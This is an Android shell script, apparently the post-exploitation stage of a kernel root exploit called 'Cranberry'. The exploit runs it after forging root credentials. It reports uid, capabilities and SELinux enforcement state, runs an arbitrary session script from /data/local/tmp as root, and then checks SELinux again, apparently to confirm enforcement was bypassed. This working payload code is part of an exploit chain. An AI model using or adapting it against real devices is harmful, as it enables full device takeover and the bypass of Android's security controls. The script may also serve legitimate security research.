#!/system/bin/sh
# Cranberry payload bridge. The runtime exploit execs this script as
# /system/bin/sh after its final callback installs a full-capability fake cred
# and the CPU5 worker normalizes uid/gid, so this process starts as uid 0.
set -u

echo "===== cranberry payload bridge ====="
echo "CRANBERRY_PAYLOAD_START $(date 2>/dev/null)"
echo "BRIDGE_PID=$$"
echo "--- identity ---"
id
echo "--- status ---"
grep -E '^(Name|Uid|Gid|CapInh|CapPrm|CapEff|CapBnd|CapAmb|NoNewPrivs|Seccomp):' /proc/self/status 2>/dev/null
echo "--- selinux ---"
echo "BRIDGE_ENFORCE_RAW=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
echo "BRIDGE_GETENFORCE=$(getenforce 2>/dev/null)"
echo "BRIDGE_CONTEXT=$(cat /proc/self/attr/current 2>/dev/null)"
echo "--- session ---"
SESSION=/data/local/tmp/session.sh
if [ -f "$SESSION" ]; then
  sh "$SESSION"
  rc=$?
else
  echo "BRIDGE_ERROR: $SESSION is missing"
  rc=127
fi
echo "SESSION_RC=$rc"
echo "--- after session ---"
echo "BRIDGE_ENFORCE_AFTER_RAW=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
echo "BRIDGE_GETENFORCE_AFTER=$(getenforce 2>/dev/null)"
echo "CRANBERRY_PAYLOAD_DONE rc=$rc"
exit "$rc"
